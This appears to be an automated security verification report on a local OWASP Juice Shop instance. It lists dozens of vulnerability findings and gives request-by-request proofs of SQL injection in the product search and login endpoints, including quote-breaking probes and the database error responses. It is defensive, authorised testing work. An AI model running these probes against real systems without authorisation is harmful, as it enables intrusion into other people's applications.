# Verification report

- **Target:** http://127.0.0.1:3000 (local) · build unknown
- **Assessment:** /home/runner/work/appsec-analyzer-test/appsec-analyzer-test/.work/runs/juice-shop/standard/20261216-054845/assessment/appsec-assessment-juice-shop-standard.yaml · [the Analyzer's report](../assessment/appsec-assessment-juice-shop-standard.html)
- **Run:** 2026-12-16 06:25 UTC · AppSec Verifier 0.1.0a1 (793d18ff, 2026-12-15) · model claude-sonnet-5 · effort low
- **Mode:** intrusive, writes allowed; what the test created stays on the target
- **Scope:** scope file of appsec-analyzer-test suite
- **Authorisation:** confirmed (ci-flag) at 2026-12-16 06:25 UTC
- **Evidence:** the proofs of concept and screenshots may show target data; review before sharing.

## This run

- **Status** Partial · time limit reached
- **Coverage** 16/48 scheduled findings started (33%) · 20/60 runs including variants
- **Undecided** 8 insufficient evidence · 2 other · 1 missing prerequisite · 1 no progress · 1 limit reached (by attempt)
- **Test agent** 172 model calls · 1200.41s · $4.6620 at API prices
- **Technical QA** 21 model calls · 318.17s · $1.6233 at API prices
- **Presentation** 17 model calls · 206.36s · $0.6942 at API prices
- **Evidence QA** 2 model calls · 5.54s · $0.0464 at API prices

## Summary

🟥 **6 verified** · 🟧 1 undecided · supporting evidence · 🟨 9 undecided · ▫ 98 not tested · 114 of 114 findings selected · no rating changed

### SQL injection · 2 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified (3 variants)** | [T-005](#t-005) · SQL injection in product search query — routes/search.ts:23 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |
| 🟥 **Verified (2 variants)** | [T-011](#t-011) · SQL injection in login query allows authentication bypass — routes/login.ts:34 | 🔴 Critical | A syntax break in the declared input raised a backend engine error that its balanced counterpart did not. |

### NoSQL injection · 0 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟨 Undecided (3 variants) | [T-033](#t-033) · Server-side JavaScript injection in MarsDB $where queries | 🟠 High | No proof: the test ran, but the complementary true predicates did not produce the same observation. |
| 🟨 Undecided | [T-083](#t-083) · Review id from request body used — routes/likeProductReviews.ts:25 | 🟡 Medium | No proof: the test ran, but the controls stopped at step 12, where control 'baseline #1' got no answer. |

### Code injection · 0 of 2 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟨 Undecided | [T-006](#t-006) · Code injection — routes/userProfile.ts:65 | 🔴 Critical | No proof: the test ran, but the controls stopped at step 23, where control 'baseline #1' was redirected (HTTP 302) and did not reach the handler. |
| 🟨 Undecided (2 variants) | [T-029](#t-029) · Request body evaluated in notevil sandbox — routes/b2bOrder.ts:23 | 🟠 High | Prerequisite not met: the target did not show that rceChallenge or rceOccupyChallenge is enabled so the vm.runInContext evaluation branch executes. |

### Access control · 4 of 10 verified

| Result | Finding | Severity | What the test showed |
| --- | --- | --- | --- |
| 🟥 **Verified** | [T-041](#t-041) · Unauthenticated memories endpoint exposes user records — routes/memory.ts:24 | 🟠 High | Without a login the same answer as account-1, compared in code; a random path next to it: 500. |
| 🟥 **Verified** | [T-053](#t-053) · User list readable by any authenticated user — server.ts:393 | 🟠 High | A normal account got the same answer as the privileged account. |
| 🟥 **Verified (2 variants)** | [T-055](#t-055) · Any authenticated user can read other users' records — server.ts:395 | 🟠 High | Another account got the owner's identical answer for a record that names the owner's user name. |
| 🟥 **Verified** | [T-058](#t-058) · Server log files served without authentication or role — server.ts:306 | 🟠 High | Without a login the same answer as account-1, compared in code; a random path next to it: 404. |
| 🟧 Undecided · supporting evidence | [T-044](#t-044) · Basket read without ownership check — routes/basket.ts:19 | 🟠 High | Two accounts received the same record. Anonymous access was refused and the second account received different content for another record. The test did not establish that the first record was private to one account. |
| 🟨 Undecided | [T-012](#t-012) · Passkey registration overwrites another user's — routes/passkey.ts:142 | 🔴 Critical | Agent's assessment: The finding requires POSTing a valid WebAuthn attestation (register-verify) whose credentialID matches a victim's existing credential id, to trigger the global findOne({where:{credentialID}}) overwrit |
| 🟨 Undecided | [T-001](#t-001) · Systemic Attacker-Controlled Owner ID | 🔴 Critical | Agent stuck: it kept repeating a step it had already taken. A new run may get further. |
| 🟨 Undecided (2 variants) | [T-004](#t-004) · Basket resources not bound to the caller | 🟠 High | Limit reached: the test agent's steps for this finding; raise them with --max-attempts. |
| 🟨 Undecided | [T-056](#t-056) · Recycle records readable by id without authentication — server.ts:418 | 🟠 High | No proof: the agent's confirmation failed the proof check: the owner's read does not show the marker. |
| 🟨 Undecided | [T-057](#t-057) · Encryption key directory served without authentication — server.ts:301 | 🟠 High | Needs a rule: access was observed, but no rule says it should be refused; access_rules or access_policies in the scope declare it. |

🟥 verified, also without exploit · 🟧 undecided with supporting evidence · 🟨 undecided · ⬜ not verified: the tested requests did not show the weakness, which does not mean it is absent · ▫ not tested. Severity as in the assessment: 🔴 Critical, 🟠 High, 🟡 Medium, 🟢 Low.

### Not tested

| Finding | Severity | Why not tested |
| --- | --- | --- |
| <a id="t-046"></a>T-046 · Hardcoded TLS private key in Terraform | 🔴 Critical | no test method for CWE-798 |
| <a id="t-063"></a>T-063 · Registration accepts privileged role field from request body — server.ts:452 | 🔴 Critical | no test method for CWE-915 |
| <a id="t-002"></a>T-002 · Security Question Password Reset | 🟠 High | no test method for CWE-640 |
| <a id="t-003"></a>T-003 · Session Token Stored in localStorage | 🟠 High | no test method for CWE-922 |
| <a id="t-014"></a>T-014 · Chat identity taken from unverified JWT — routes/chat.ts:45 | 🟠 High | no test method for CWE-347 |
| <a id="t-016"></a>T-016 · Passkey login issues session without valid signature — routes/passkey.ts:222 | 🟠 High | no test method for CWE-347 |
| <a id="t-017"></a>T-017 · JWT verify call missing algorithms allowlist | 🟠 High | no test method for CWE-347 |
| <a id="t-018"></a>T-018 · Password change without current password — routes/changePassword.ts:39 | 🟠 High | no test method for CWE-620 |
| <a id="t-019"></a>T-019 · OAuth implicit flow without state, PKCE or audience — login.component.ts:173 | 🟠 High | no test method for CWE-345 |
| <a id="t-020"></a>T-020 · Account recovery relies on guessable security answer with spoofable limiter | 🟠 High | no test method for CWE-640 |
| <a id="t-021"></a>T-021 · OAuth account password derived from public e-mail — oauth.component.ts:31 | 🟠 High | no test method for CWE-1391 |
| <a id="t-022"></a>T-022 · Predictable password derived from OAuth email — oauth.component.ts:47 | 🟠 High | no test method for CWE-1391 |
| <a id="t-023"></a>T-023 · Non-cryptographic RNG for a secret/token — lib/insecurity.ts:53 | 🟠 High | no test method for CWE-330 |
| <a id="t-026"></a>T-026 · JWT verification helper does not pin the algorithm — lib/insecurity.ts:55 | 🟠 High | no test method for CWE-347 |
| <a id="t-027"></a>T-027 · Request body controls template layout path in data erasure | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-028"></a>T-028 · Zip entry path traversal on file upload — routes/fileUpload.ts:34 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-030"></a>T-030 · Basket item update not bound to the caller — routes/basketItems.ts:68 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-034"></a>T-034 · Input compiled as template source — routes/userProfile.ts:90 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-035"></a>T-035 · Stored XSS — about.component.ts:120 | 🟠 High | needs the proof browser: Playwright and Google Chrome |
| <a id="t-036"></a>T-036 · Stored XSS — administration.component.ts:92 | 🟠 High | needs the proof browser: Playwright and Google Chrome |
| <a id="t-037"></a>T-037 · DOM XSS from last login IP rendered as trusted — last-login-ip.component.ts:40 | 🟠 High | needs the proof browser: Playwright and Google Chrome |
| <a id="t-038"></a>T-038 · DOM XSS — search-result.component.html:11 | 🟠 High | needs the proof browser: Playwright and Google Chrome |
| <a id="t-039"></a>T-039 · Search query parameter reflected as trusted — search-result.component.ts:146 | 🟠 High | needs the proof browser: Playwright and Google Chrome |
| <a id="t-040"></a>T-040 · Encryption key and log directories served — routes/keyServer.ts:14 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-042"></a>T-042 · XML external entity loading enabled in parser — lib/xml.ts:35 | 🟠 High | no test method for CWE-611 |
| <a id="t-043"></a>T-043 · XML parser resolves external entities in uploads — lib/xml.ts:38 | 🟠 High | no test method for CWE-611 |
| <a id="t-047"></a>T-047 · Server-side request forgery in profile — routes/profileImageUrlUpload.ts:24 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-048"></a>T-048 · Session cookie issued without HttpOnly — routes/updateUserProfile.ts:42 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-049"></a>T-049 · JWT session token stored in localStorage and flagless — login.component.ts:150 | 🟠 High | needs the session cookie to check: session_checks in a scope file |
| <a id="t-050"></a>T-050 · Passwords stored with unsalted MD5 hash in user model setter — models/user.ts:73 | 🟠 High | no test method for CWE-916 |
| <a id="t-051"></a>T-051 · Full user record embedded in signed JWT — routes/login.ts:24 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-052"></a>T-052 · Unsalted MD5 used for credential hashing — lib/insecurity.ts:41 | 🟠 High | no test method for CWE-328 |
| <a id="t-054"></a>T-054 · Basket ownership check bypassed with duplicate — routes/basketItems.ts:42 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-059"></a>T-059 · Sensitive Routes Registered Without Authentication Middleware | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-061"></a>T-061 · Missing authorization and ownership checks on generated API — server.ts:538 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-062"></a>T-062 · Product update route has no authorization guard — server.ts:538 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-064"></a>T-064 · Address update lacks ownership check — server.ts:480 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-099"></a>T-099 · Unauthenticated socket connection discloses — registerWebsocketEvents.ts:28 | 🟠 High | the run's time limit was reached by an earlier finding |
| <a id="t-065"></a>T-065 · Unauthenticated product review — routes/createProductReviews.ts:26 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-066"></a>T-066 · OAuth implicit flow without state parameter — login.component.ts:173 | 🟡 Medium | no test method for CWE-352 |
| <a id="t-067"></a>T-067 · Password reset enforces no password strength policy — routes/resetPassword.ts:26 | 🟡 Medium | no test method for CWE-521 |
| <a id="t-068"></a>T-068 · Missing Container Image Signing — ci.yml:1 | 🟡 Medium | no test method for CWE-347 |
| <a id="t-069"></a>T-069 · Heroku CLI installed by piping curl to shell — ci.yml:352 | 🟡 Medium | no test method for CWE-494 |
| <a id="t-070"></a>T-070 · Untrusted npm Install/Postinstall Scripts Enabled | 🟡 Medium | no test method for CWE-506 |
| <a id="t-071"></a>T-071 · Unpinned package installed in job — frontend-bundle-analysis.yml:42 | 🟡 Medium | no test method for CWE-829 |
| <a id="t-072"></a>T-072 · Third-party GitHub Actions referenced by mutable tag or branch | 🟡 Medium | no test method for CWE-829 |
| <a id="t-073"></a>T-073 · Container images built from unpinned base images | 🟡 Medium | no test method for CWE-1104 |
| <a id="t-074"></a>T-074 · Release tooling installed unpinned before packaging — release.yml:58 | 🟡 Medium | no test method for CWE-1357 |
| <a id="t-075"></a>T-075 · Wallet top-up accepts unvalidated client-controlled amount — routes/wallet.ts:27 | 🟡 Medium | no test method for CWE-20 |
| <a id="t-076"></a>T-076 · Cookie-authenticated state changes lack CSRF protection | 🟡 Medium | no test method for CWE-352 |
| <a id="t-077"></a>T-077 · Null byte bypasses public file extension allowlist — routes/fileServer.ts:27 | 🟡 Medium | no test method for CWE-626 |
| <a id="t-078"></a>T-078 · Complaint creation accepts client-supplied UserId — server.ts:412 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-079"></a>T-079 · Recycle creation accepts client-supplied UserId — server.ts:416 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-080"></a>T-080 · Feedback creation accepts a body-supplied owner UserId — server.ts:432 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-081"></a>T-081 · Feedback creation accepts caller-chosen UserId in body — server.ts:436 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-082"></a>T-082 · Security answer creation accepts owner UserId from body — server.ts:538 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-084"></a>T-084 · Client-supplied chat history and username enter model — routes/chat.ts:207 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-085"></a>T-085 · DOM XSS — data-export.component.ts:72 | 🟡 Medium | needs the proof browser: Playwright and Google Chrome |
| <a id="t-086"></a>T-086 · Product descriptions trusted as HTML — search-result.component.ts:113 | 🟡 Medium | needs the proof browser: Playwright and Google Chrome |
| <a id="t-087"></a>T-087 · Order ID trusted as HTML — track-result.component.ts:49 | 🟡 Medium | needs the proof browser: Playwright and Google Chrome |
| <a id="t-088"></a>T-088 · Sanitization skipped in product description setter — models/product.ts:61 | 🟡 Medium | no test method for CWE-116 |
| <a id="t-089"></a>T-089 · FTP file allow-list bypassed by poison null byte — routes/fileServer.ts:27 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-090"></a>T-090 · Whoami exposes arbitrary user fields — routes/currentUser.ts:31 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-091"></a>T-091 · Security question endpoint reveals registered accounts — server.ts:636 | 🟡 Medium | no test method for CWE-204 |
| <a id="t-092"></a>T-092 · Log directory and files served without authentication — server.ts:304 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-093"></a>T-093 · Plaintext HTTP listener forwards without HTTPS redirect — networking.tf:160 | 🟡 Medium | no test method for CWE-319 |
| <a id="t-094"></a>T-094 · Encryption keys served without authentication — routes/keyServer.ts:14 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-095"></a>T-095 · Data export orders matched by masked email — routes/dataExport.ts:33 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-096"></a>T-096 · Order history keyed by vowel-masked email — routes/orderHistory.ts:16 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-097"></a>T-097 · Compute Resource With a Public IP Address — main.tf:109 | 🟡 Medium | no test method for CWE-668 |
| <a id="t-098"></a>T-098 · Compute Resource With a Public IP Address — terraform/main.tf:109 | 🟡 Medium | no test method for CWE-668 |
| <a id="t-100"></a>T-100 · Passwords sent in GET query string — user.service.ts:54 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-101"></a>T-101 · OAuth access token carried in URL fragment and userinfo — user.service.ts:68 | 🟡 Medium | no test method for CWE-598 |
| <a id="t-102"></a>T-102 · JWT read from localStorage for API calls — request.interceptor.ts:16 | 🟡 Medium | no test method for CWE-922 |
| <a id="t-103"></a>T-103 · Authentication-details lists all users — routes/authenticatedUsers.ts:25 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-104"></a>T-104 · Broken unsalted MD5 hash primitive used for passwords — lib/insecurity.ts:41 | 🟡 Medium | no test method for CWE-328 |
| <a id="t-105"></a>T-105 · Hardcoded HMAC key for security answers — lib/insecurity.ts:42 | 🟡 Medium | no test method for CWE-798 |
| <a id="t-106"></a>T-106 · Session token cookie set without HttpOnly, Secure — lib/insecurity.ts:192 | 🟡 Medium | needs the session cookie to check: session_checks in a scope file |
| <a id="t-107"></a>T-107 · Unbounded unauthenticated chat consumption — routes/chat.ts:207 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-108"></a>T-108 · Untyped socket payloads can crash handlers — registerWebsocketEvents.ts:45 | 🟡 Medium | no test method for CWE-248 |
| <a id="t-109"></a>T-109 · Unbounded wallet address set growth enables memory — routes/web3Wallet.ts:16 | 🟡 Medium | no test method for CWE-770 |
| <a id="t-110"></a>T-110 · Final Container Stage Lacks a Known Non-Root User — Dockerfile:1 | 🟡 Medium | no test method for CWE-250 |
| <a id="t-111"></a>T-111 · Missing Workflow Permissions Block | 🟡 Medium | no test method for CWE-732 |
| <a id="t-112"></a>T-112 · Coupon tool lacks server-side discount cap — routes/chat.ts:185 | 🟡 Medium | no test method for CWE-20 |
| <a id="t-113"></a>T-113 · Deluxe upgrade without payment — routes/deluxe.ts:43 | 🟡 Medium | no test method for CWE-20 |
| <a id="t-114"></a>T-114 · Product creation allowed for any authenticated user — server.ts:399 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-115"></a>T-115 · Basket coupon update without ownership check — routes/coupon.ts:18 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-116"></a>T-116 · Product review creation trusts — routes/createProductReviews.ts:26 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-117"></a>T-117 · Basket checkout lacks ownership check — routes/order.ts:35 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-118"></a>T-118 · Order tracking returns any order by identifier — routes/trackOrder.ts:18 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-119"></a>T-119 · Review update lacks ownership check — routes/updateProductReviews.ts:18 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-120"></a>T-120 · Any authenticated user can delete any feedback — server.ts:391 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-121"></a>T-121 · Complaint list readable by any authenticated user — server.ts:411 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-122"></a>T-122 · Hint update route lacks any authorization guard — server.ts:538 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-123"></a>T-123 · Admin configuration endpoint has no authorization — server.ts:644 | 🟡 Medium | the run's time limit was reached by an earlier finding |
| <a id="t-124"></a>T-124 · Privacy request creation accepts UserId from request body — server.ts:474 | 🟡 Medium | no test method for CWE-915 |
| <a id="t-125"></a>T-125 · Chatbot coupon tool has no server-side discount limit — routes/chat.ts:185 | 🟡 Medium | no test method for CWE-1427 |
| <a id="t-126"></a>T-126 · User list exposed to any authenticated user — server.ts:638 | 🟡 Medium | the run's time limit was reached by an earlier finding |

## Tested findings

### SQL injection

<a id="t-005"></a>
#### 🟥 T-005 · SQL injection in product search query — routes/search.ts:23 · variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-16 06:25 UTC | [F-005](../assessment/appsec-assessment-juice-shop-standard.html#t-005) |

**What the test showed:** SQL injection through q, because only a syntax break in q makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 5, 11: no engine error; balanced '"', steps 7, 13: no engine error; balanced '`', steps 9, 15: no engine error; syntax break "'", steps 4, 10: engine error; syntax break '"', steps 6, 12: no engine error; syntax break '`', steps 8, 14: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **4** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **5** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **6** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **7** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **8** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **9** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |
| **10** | `GET /rest/products/search?q=apple%27` | anonymous | 500, 994 bytes |
| **11** | `GET /rest/products/search?q=apple%27%27` | anonymous | 200, 30 bytes |
| **12** | `GET /rest/products/search?q=apple%22` | anonymous | 200, 30 bytes |
| **13** | `GET /rest/products/search?q=apple%22%22` | anonymous | 200, 30 bytes |
| **14** | `GET /rest/products/search?q=apple%60` | anonymous | 200, 30 bytes |
| **15** | `GET /rest/products/search?q=apple%60%60` | anonymous | 200, 30 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-005-8addb3c40839f8db-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Control · step 5** (balanced "'") · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
input, decoded: apple''
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%27%27⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 7** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 9** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 11** (balanced "'") · `GET /rest/products/search?q=apple%27%27` as anonymous → 200, 30 bytes

```text
input, decoded: apple''
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%27%27⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 13** (balanced '"') · `GET /rest/products/search?q=apple%22%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple""
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Control · step 15** (balanced '`') · `GET /rest/products/search?q=apple%60%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple``
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 4** (syntax break "'") · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
input, decoded: apple'
engine error: yes
```

```http
GET /rest/products/search?q=⟦apple%27⟧ HTTP/1.1

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error: ⟦SQLITE_ERROR: near "'%'": syntax error⟧ OWASP Juice Shop (Express ^4.22.1) 500 Error: SQLITE_ERROR: near "'%'": syntax error
```

**Attack · step 6** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 8** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 10** (syntax break "'") · `GET /rest/products/search?q=apple%27` as anonymous → 500, 994 bytes

```text
input, decoded: apple'
engine error: yes
```

```http
GET /rest/products/search?q=⟦apple%27⟧ HTTP/1.1

HTTP/1.1 500 Internal Server Error
content-type: text/html; charset=utf-8

Visible text: Error: ⟦SQLITE_ERROR: near "'%'": syntax error⟧ OWASP Juice Shop (Express ^4.22.1) 500 Error: SQLITE_ERROR: near "'%'": syntax error
```

**Attack · step 12** (syntax break '"') · `GET /rest/products/search?q=apple%22` as anonymous → 200, 30 bytes

```text
input, decoded: apple"
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%22⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**Attack · step 14** (syntax break '`') · `GET /rest/products/search?q=apple%60` as anonymous → 200, 30 bytes

```text
input, decoded: apple`
engine error: no
```

```http
GET /rest/products/search?q=⟦apple%60⟧ HTTP/1.1

HTTP/1.1 200 OK
content-type: application/json; charset=utf-8

{"status":"success","data":[]}
```

**How the verification went**

The test description uses the recorded actions. The agent’s notes appear separately.

- **Idea** — The application may interpret input in `/rest/products/search` as code.
- **Test** — Recorded 12 HTTP responses, including responses to syntax-breaking and balanced inputs.
- **Result** — A syntax break in the declared input raised a backend engine error that its balanced counterpart did not.
- **Verdict** — 🔴 **Verified.**

<details>
<summary>technical detail &amp; the agent's own words</summary>

```text
Endpoint   GET /rest/products/search
Responses  crafted 500 · 200

the agent said: "q is concatenated unescaped into SQL LIKE query; control-character probe to check for syntax-breaking behavior before marker test."
```

</details>

Cross-run key `routes/search.ts|CWE-89` · files: `evidence/T-005-8addb3c40839f8db-exchanges.json`, `evidence/T-005-8addb3c40839f8db-poc.har` · [test details](#details-t-005)

#### ▫ T-005 · SQL injection in product search query — routes/search.ts:23 · variant variant-002

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-005](../assessment/appsec-assessment-juice-shop-standard.html#t-005) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/search.ts|CWE-89`

#### ▫ T-005 · SQL injection in product search query — routes/search.ts:23 · variant variant-003

| Result | Severity | Weakness | In the assessment report |
| --- | --- | --- | --- |
| ▫ **Not tested** | 🔴 Critical, unchanged | CWE-89 · injection | [F-005](../assessment/appsec-assessment-juice-shop-standard.html#t-005) |

**Why not confirmed:** Not tested: the finding was already confirmed through variant-001.

Cross-run key `routes/search.ts|CWE-89`

<a id="t-011"></a>
#### 🟥 T-011 · SQL injection in login query allows authentication bypass — routes/login.ts:34 · variant variant-001

| Result | Severity | Weakness | Technical QA | Tested | In the assessment report |
| --- | --- | --- | --- | --- | --- |
| 🟥 **Verified**, medium confidence | 🔴 Critical, unchanged | CWE-89 · injection | not-reviewed | 2026-12-16 06:26 UTC | [F-011](../assessment/appsec-assessment-juice-shop-standard.html#t-011) |

**What the test showed:** SQL injection through email, because only a syntax break in email makes the backend fail with an engine error.

- ✓ **Why this proves it:** Only the syntax break raised a backend engine error, its balanced counterpart did not, so the backend parses the input as code.
- ✓ **All steps:** balanced "'", steps 6, 12: no engine error; balanced '"', steps 8, 14: no engine error; balanced '`', steps 10, 16: no engine error; syntax break "'", steps 5, 11: engine error; syntax break '"', steps 7, 13: no engine error; syntax break '`', steps 9, 15: no engine error.

The Verifier checked this in code against the recorded steps; a model's verdict alone never confirms.

- **Application screenshot:** none, the proof browser is unavailable.

**Requests** (bold: the steps the proof rests on)

| Step | Request | Identity | Answer |
| --- | --- | --- | --- |
| **5** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **6** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **7** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **8** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **9** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **10** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **11** | `POST /rest/user/login` | anonymous | 500, 1449 bytes |
| **12** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **13** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **14** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **15** | `POST /rest/user/login` | anonymous | 401, 26 bytes |
| **16** | `POST /rest/user/login` | anonymous | 401, 26 bytes |

##### Proof of concept

⟦…⟧ marks what the proof rests on. All requests and responses: `evidence/T-011-6b8c42e19bb6cbf5-poc.har`.

```text
Excerpts composed by the Verifier: the test agent composed no presentation.
```

**Control · step 6** (balanced "'") · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com⟧'⟦'"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 8** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 10** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 12** (balanced "'") · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com⟧'⟦'"}⟧

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 14** (balanced '"') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com\⟧"⟦\⟧""}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Control · step 16** (balanced '`') · `POST /rest/user/login` as anonymous → 401, 26 bytes

```text
engine error: no
```

```http
POST /rest/user/login HTTP/1.1
content-type: application/json

{"password":"[credential withheld]","email":"⟦vrf7b7db2a5@example.com``⟧"}

HTTP/1.1 401 Unauthorized
content-type: text/html; charset=utf-8

Invalid email or password.
```

**Attack · step 5** (syntax break "'") · `POST /rest/user/login` as anonymous → 500, 1449 bytes

```text
engine error: yes
```

